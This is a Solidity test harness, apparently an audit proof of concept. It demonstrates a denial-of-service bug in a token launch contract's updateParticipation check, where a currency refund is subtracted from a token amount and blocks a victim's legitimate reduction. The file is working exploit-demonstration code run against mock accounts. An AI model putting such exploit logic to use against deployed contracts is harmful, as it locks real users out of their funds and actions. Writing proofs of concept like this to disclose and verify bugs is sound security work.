// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_191_L00_r5 is ExhibitHarness {
    bytes32 constant GROUP = "grp_price2_0000000000000000000";
    bytes32 constant UID1 = "attackerUserId0000000000000000";
    bytes32 constant UID2 = "victim2UserId000000000000000";
    bytes32 constant UID3 = "victim3UserId000000000000000";
    address user3 = address(0x3333);

    function _setupGroup() internal {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 40 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cc, s);
    }

    function _participate(address user, bytes32 partId, bytes32 userId, uint256 tokenAmount) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user);
        currency.approve(address(launch), 2 * tokenAmount);
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _updateCalldata(address user, bytes32 prevId, bytes32 newId, bytes32 userId, uint256 newTokenAmount)
        internal
        view
        returns (bytes memory)
    {
        UpdateParticipationRequest memory r = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        return abi.encodeCall(Launch.updateParticipation, (r, sig));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupGroup();

        // fund user3 from victim user2 (user2 has 1000e18, needs 200e18 own + 100e18 for user3)
        vm.prank(user2);
        currency.transfer(user3, 100 * 10 ** launch.tokenDecimals());

        // victim2 participates with 100 tokens (200 currency)
        _participate(user2, "part_v2_0000000000000000000000", UID2, 100 * 10 ** launch.tokenDecimals());

        // probe before: victim2 legitimately reduces 100 -> 90 tokens (refund 20 currency)
        // 100 - 20 = 80 >= min 40, so this succeeds.
        bytes memory beforeData = _updateCalldata(
            user2,
            "part_v2_0000000000000000000000",
            "part_v2b_000000000000000000000",
            UID2,
            90 * 10 ** launch.tokenDecimals()
        );
        vm.prank(user2);
        bool okBefore = _probe("legit_reduce", address(launch), beforeData);
        assertTrue(okBefore, "before probe failed");

        // attacker participates (state-changing call between probes)
        _attacker(user1);
        _participate(user1, "part_a_0000000000000000000000", UID1, 50 * 10 ** launch.tokenDecimals());

        // victim3 participates with 50 tokens (100 currency)
        _participate(user3, "part_v3_0000000000000000000000", UID3, 50 * 10 ** launch.tokenDecimals());

        // probe after: victim3 legitimately reduces 50 -> 40 tokens (refund 20 currency).
        // Vulnerable check: 50 (tokens) - 20 (currency) = 30 < min 40 -> reverts.
        bytes memory afterData = _updateCalldata(
            user3,
            "part_v3_0000000000000000000000",
            "part_v3b_000000000000000000000",
            UID3,
            40 * 10 ** launch.tokenDecimals()
        );
        vm.prank(user3);
        bool okAfter = _probe("legit_reduce", address(launch), afterData);
        assertFalse(okAfter, "legitimate reduction was not blocked (no DoS)");
    }
}

